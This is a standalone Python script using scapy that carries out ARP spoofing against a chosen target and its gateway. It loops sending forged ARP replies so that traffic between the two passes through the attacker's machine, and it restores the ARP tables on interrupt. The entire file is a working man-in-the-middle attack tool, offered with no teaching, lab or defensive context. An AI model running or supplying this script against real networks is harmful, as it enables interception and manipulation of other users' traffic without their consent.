#!/usr/bin/env python3

import scapy.all as scapy
import argparse
import time
import sys


def get_arguments():
    parser = argparse.ArgumentParser(description="Perform ARP spoofing between a target and a gateway")
    parser.add_argument("-t", "--target", dest="target_ip", required=True, help="Target IP address")
    parser.add_argument("-g", "--gateway", dest="gateway_ip", required=True, help="Gateway IP address")
    return parser.parse_args()


def get_mac(ip):
    arp_request = scapy.ARP(pdst=ip)
    broadcast = scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
    arp_request_broadcast = broadcast / arp_request
    answered_list = scapy.srp(arp_request_broadcast, timeout=2, verbose=False)[0]

    if answered_list:
        return answered_list[0][1].hwsrc
    return None


def spoof(target_ip, spoof_ip):
    target_mac = get_mac(target_ip)
    if not target_mac:
        print(f"[-] Could not find MAC for {target_ip}")
        return False
    packet = scapy.Ether(dst=target_mac) / scapy.ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip)
    scapy.sendp(packet, verbose=False)
    return True


def restore(destination_ip, source_ip):
    destination_mac = get_mac(destination_ip)
    source_mac = get_mac(source_ip)
    if destination_mac and source_mac:
        packet = scapy.Ether(dst=destination_mac) / scapy.ARP(
            op=2, pdst=destination_ip, hwdst=destination_mac, psrc=source_ip, hwsrc=source_mac
        )
        scapy.sendp(packet, count=4, verbose=False)


if __name__ == "__main__":
    options = get_arguments()
    target_ip = options.target_ip
    gateway_ip = options.gateway_ip

    sent_packets_count = 0

    try:
        while True:
            spoof(target_ip, gateway_ip)
            spoof(gateway_ip, target_ip)
            sent_packets_count += 2
            print(f"\r[+] Packets sent: {sent_packets_count}", end="")
            sys.stdout.flush()
            time.sleep(2)
    except KeyboardInterrupt:
        print("\n[-] CTRL+C detected. Resetting ARP tables, please wait...\n")
        restore(target_ip, gateway_ip)
        restore(gateway_ip, target_ip)
        print("[+] ARP tables restored.\n")
